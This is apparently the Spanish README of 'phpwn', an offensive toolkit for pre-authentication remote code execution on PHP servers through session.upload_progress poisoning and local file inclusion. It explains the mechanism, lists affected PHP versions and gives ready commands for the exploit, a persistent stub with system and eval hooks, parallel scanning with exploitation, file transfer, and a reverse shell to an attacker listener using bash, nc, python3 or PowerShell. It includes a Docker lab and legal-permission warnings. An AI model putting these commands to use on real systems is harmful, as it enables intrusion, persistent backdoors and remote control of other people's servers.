<div align="center">
  <img src="docs/assets/banner.png" alt="phpwn — session.upload_progress → LFI → RCE" width="100%">

  **Cadena de RCE pre-auth en PHP: `session.upload_progress` → LFI → shell.**

  *Leer antes de disparar. No exagerar. Dejar el objetivo como lo encontraste.*

  ![Python](https://img.shields.io/badge/Python-3.9%2B-3776AB?style=flat-square&logo=python&logoColor=white)
  ![Dependencias](https://img.shields.io/badge/dependencias-ninguna-2ea043?style=flat-square)
  ![Enfoque](https://img.shields.io/badge/enfoque-red%20team-e84c40?style=flat-square)
  ![Licencia](https://img.shields.io/badge/licencia-MIT-a371f7?style=flat-square)
  ![Tests](https://img.shields.io/badge/tests-68%20passing-2ea043?style=flat-square)
  ![CI](https://github.com/notnomoro/phpwn/actions/workflows/ci.yml/badge.svg)

  ➡️ [Instalación](docs/instalacion.md) | [Comandos](docs/comandos.md) | [Laboratorio](lab/README.md) | [Reportar un problema](https://github.com/notnomoro/phpwn/issues) ⬅️

  <br>

  <img src="docs/screenshots/exploit.gif?v=5" alt="phpwn exploit: RCE confirmado con stub plantado" width="780">
</div>

---

# 🎯 ¿Qué es esto?

El toolkit de la cadena `session.upload_progress` → LFI → RCE, **hecho para
no disparar a ciegas**. Antes de la carrera, `diagnose` prueba cada parámetro
y te dice si el objetivo tiene un `include()` de verdad. Si lo tiene, la
sesión se envenena, el stub se planta y cada comando es una sola petición.

Nada de memoria, nada de subir un `.php` que el CMS sirva como texto: el
bloque viaja en base64 dentro de la sesión y lo ejecuta el propio servidor.

*Pre-auth RCE chain for CVE-2026-109618 / CVE-2026-109619: sink discovery
first, then a poisoned session file, an `include()` and a shell.*

### ⚡ En 30 segundos

| Pregunta | Respuesta corta |
|---|---|
| ¿Qué hace? | Envenena un fichero de sesión PHP y lo ejecuta vía LFI: RCE pre-auth |
| ¿Contra qué funciona? | PHP con `include()` alcanzable y `session.upload_progress` activo (Apache `mod_php` o FPM; no `php -S`) |
| ¿Cómo empiezo? | `pip install .` y `phpwn diagnose https://objetivo/` |
| ¿Y si no hay sink? | Te lo dice (`none`) con pistas, en vez de gastar peticiones |
| ¿Es legal? | Solo con permiso escrito: escribe ficheros en el objetivo |

### Versiones afectadas

El parche llegó por rama; todo lo anterior lleva la cadena:

| Rama de PHP | Afectada si… |
|---|---|
| ≤ 8.1 (EOL) | Siempre: no hubo parche |
| 8.2 | `< 8.2.35` |
| 8.3 | `< 8.3.36` |
| 8.4 | `< 8.4.27` |
| 8.5 | `< 8.5.12` |

Ojo: la versión es solo una pista. Lo que decide es el sink, y eso se
comprueba con `diagnose`, no con la cabecera de PHP.

# ✨ Características

- **Mira antes de disparar.** `diagnose` clasifica cada parámetro:
  `confirmed` si lee `/etc/passwd` (o `win.ini` en Windows), `reactive` si
  solo cambia la respuesta, `ignored` si el router lo tira.
- **Si no hay sink, lo dice.** `probe` devuelve 1 y `exploit` no gasta la
  carrera contra un Laravel que nunca va a incluir nada.
- **Stub con dos ganchos.** `c` lanza comandos del sistema; `p` hace `eval`
  de PHP puro y sobrevive a `disable_functions`.
- **Modo `--php`.** Evalúa PHP directamente cuando `system` y compañía están
  apagados. `exploit --php 'echo 6*7;'` y listo.
- **Reverse shell sin salir.** `revshell` levanta el listener, prueba las
  variantes (`bash`, `nc`, `python3`, PowerShell) y te deja la sesión
  abierta. `listen` es el listener suelto, estilo netcat.
- **Todo por tu proxy.** `--proxy http://127.0.0.1:8080` enruta también el
  multipart de la carrera (túnel CONNECT): Burp o ZAP lo ven todo.
- **Sube y baja ficheros.** En la shell interactiva: `.upload`, `.download`,
  `.php` y `.tty`.
- **Va con el ritmo del objetivo.** Límite propio, reintento en 429 con
  `Retry-After` y backoff en 5xx.
- **Se adapta al sink.** `--where query|post|cookie`, `--inject` con
  plantillas, `--save-path` si conoces `session.save_path` y
  `--param-wordlist` para tu propia lista.

# 🛠️ Instalación

Con pip (queda el comando `phpwn` en el PATH):

```bash
git clone https://github.com/notnomoro/phpwn.git
cd phpwn
pip install .
phpwn --version
```

Sin instalar nada, Python 3.9 o posterior:

```bash
python3 phpwn.py diagnose https://objetivo/
python3 phpwn.py exploit  https://objetivo/ --lfi-param page -c 'id; uname -a'
```

El laboratorio, con Docker:

```bash
scripts/lab-up.sh          # en Windows: scripts\lab-up.ps1
python3 phpwn.py exploit http://127.0.0.1:8181/ -c 'id'
scripts/lab-down.sh
```

Cinco servicios: cadena normal, `cleanup = Off`, sink por POST/cookie, un
router sin sink y uno endurecido con `disable_functions` donde solo entra
`--php`. ¿Sin Docker? Vale cualquier Apache con `mod_php` (XAMPP incluido):
está en [Instalación](docs/instalacion.md#sin-docker).

# 🕹️ Uso

| Comando | Para qué |
|---|---|
| `diagnose` | Matriz de parámetros; dice si hay sink y qué framework hay delante |
| `probe` | Huella y veredicto en una línea, varios objetivos a la vez |
| `exploit` | Huella, descubrimiento, carrera y comando (`-c`) o PHP puro (`--php`) |
| `shell` | Shell interactiva sobre el stub: `.upload`, `.download`, `.php`, `.tty` |
| `revshell` | Listener incorporado y variantes de payload hasta que cae la sesión |
| `listen` | Listener suelto estilo netcat, para cazar cualquier shell |
| `scan` | Barrido en paralelo, con `--exploit` opcional |

```bash
phpwn diagnose https://objetivo/ -v
phpwn exploit https://objetivo/ --lfi-param page -c 'id' --dry-run
phpwn exploit https://objetivo/ --php 'phpinfo();' --proxy http://127.0.0.1:8080
phpwn revshell https://objetivo/ --lhost 10.10.14.5 --lport 4444
```

<div align="center">

<img src="docs/screenshots/diagnose.gif?v=5" alt="diagnose: matriz de parámetros con un sink confirmado" width="720">
<br><sub><b>diagnose</b> · un parámetro lee ficheros, el resto se ignora</sub>

<br><br>

<img src="docs/screenshots/shell.gif?v=5" alt="shell interactiva: comandos, PHP puro, subir y bajar ficheros" width="720">
<br><sub><b>shell</b> · cada orden es una sola petición sobre el stub</sub>

</div>

Todas las opciones, la salida JSON y los códigos de salida están en
[Comandos](docs/comandos.md).

# ⚙️ Cómo funciona

1. PHP copia `PHP_SESSION_UPLOAD_PROGRESS` dentro del fichero de sesión como
   nombre de variable, sin escapar: `upload_progress_<?php ... ?>|a:5:{...}`.
2. Un `multipart` lento mantiene el fichero en disco durante la ventana.
3. El poller pide `?page=/ruta/sess_<sid>` hasta ver los marcadores del
   comando.
4. El bloque se ejecuta y la salida se recorta entre un nonce.
5. Se planta un stub con dos ganchos (`c` para comandos, `p` para eval) junto
   a las sesiones: shells, transferencias y reverse shells salen de ahí.

El detalle, el stub y el fallback de log están en
[Cómo funciona](docs/como-funciona.md).

# 🧱 Límites

- Sin `include()` no hay cadena. Un front controller que ignora `?page=` sale
  `none` y hay que tirar de `/_ignition/health-check`, `.env.bak` o el log de
  Laravel.
- `disable_functions` apaga la shell del sistema, pero no el `eval`: usa
  `--php` o el gancho `p` del stub.
- `session.save_path` en Redis o con `open_basedir` fuera del árbol rompe la
  inclusión.
- `php -S` lee el cuerpo entero antes de ejecutar, así que la carrera no
  funciona ahí (con `cleanup = Off` sí: el fichero se queda).

La lista completa, con qué hacer en cada caso, está en
[Límites](docs/limites.md).

# 📚 Documentación

- [Instalación](docs/instalacion.md) — pip, uso sin instalar y el laboratorio, con y sin Docker
- [Comandos](docs/comandos.md) — cada comando con sus opciones, la salida JSON y los códigos de salida
- [Cómo funciona](docs/como-funciona.md) — la cadena paso a paso: carrera, nonce, stub y fallback de log
- [Arquitectura](docs/arquitectura.md) — cómo encajan los módulos (`http`, `recon`, `discovery`, `chain`…)
- [Límites](docs/limites.md) — dónde no funciona la cadena y qué hacer en cada caso
- [Alcance](docs/alcance.md) — qué escribe la herramienta en el objetivo; léelo antes de apuntar a un host ajeno
- [Seguridad](SECURITY.md) — qué queda en el objetivo y cómo retirarlo
- [Hallazgos](docs/hallazgos.md) — lo que salió mal en campo, y por qué existe `diagnose`
- [Laboratorio](lab/README.md) — los cinco servicios Docker para practicar

# 🏗️ Construido con

| Área | Qué usa |
|---|---|
| Lenguaje | Python 3.9+, solo biblioteca estándar |
| HTTP | `urllib` con un cliente único: ritmo, reintentos, timeout y proxy |
| Red cruda | Sockets con túnel CONNECT: la carrera también pasa por Burp |
| Descubrimiento | `discovery.py`: baseline, matriz, huella de framework y OS |
| Cadena | Multipart a mano, poller con hilos, nonce y base64 |
| Persistencia | Stub de dos ganchos: `system` (`c`) y `eval` puro (`p`) |
| Reverse shell | Listener propio con sockets; variantes bash/nc/python/PowerShell |
| Pruebas | `unittest` con servidores de la stdlib y CI en GitHub Actions |
| Laboratorio | Docker Compose con PHP 8.1 + Apache, cinco servicios |

# 🫶 ¿Por qué existe phpwn?

Porque me equivoqué una vez de la forma más instructiva posible. En una
prueba real, contra la API de una universidad, la versión anterior de esta
herramienta disparó veinte ventanas de carrera contra un Laravel que no
tenía ningún `include()`. Sesenta peticiones, cero resultados. La lección
quedó escrita en [Lo que salió mal en campo](docs/hallazgos.md): no fallaba
el protocolo, fallaba disparar a ciegas.

phpwn es esa lección convertida en herramienta. Primero se mira, se prueba y
se clasifica; solo se dispara cuando hay algo de verdad al otro lado. Y si
no lo hay, la herramienta lo dice en vez de fingir.

Es un proyecto personal y de aprendizaje: el laboratorio, los tests y los
docs están pensados para que cualquiera repita el experimento en casa. Si
estás empezando en seguridad, los issues con preguntas de novato también son
bienvenidos — yo también empecé sin saber qué era un sink.

# 🎪 Código abierto

Va bajo **MIT**. Puedes usarlo, cambiarlo y pasárselo a quien quieras; deja
el aviso de copyright.

- Antes de apuntarlo a un host ajeno, lee [Alcance](docs/alcance.md): escribe
  ficheros en el objetivo.
- Qué queda y cómo retirarlo, en [Seguridad](SECURITY.md).
- Si algo falla, abre un [issue](https://github.com/notnomoro/phpwn/issues)
  con la salida de `diagnose -v` y el entorno.
- Si vas a tocar el código, [Contribuir](CONTRIBUTING.md).

## 🙏 Créditos

La cadena que explota phpwn —`session.upload_progress` → LFI → RCE— es la
conocida como **php2shell**: una técnica pública, anterior a este
repositorio, con varias implementaciones abiertas. Aquí el aporte es el
orden: descubrir el sink antes de la carrera, clasificarlo con una lectura
real y no llamar «vulnerable» a una versión de PHP sin mirar el objetivo.

---

## Licencia

**MIT**. El texto está en [LICENSE](LICENSE).

<div align="center">
<sub><a href="https://notnomoro.github.io">notnomoro.github.io</a> · <a href="https://www.youtube.com/@notnomoro">YouTube</a> · <a href="https://x.com/nomorooo/">X</a></sub>
</div>
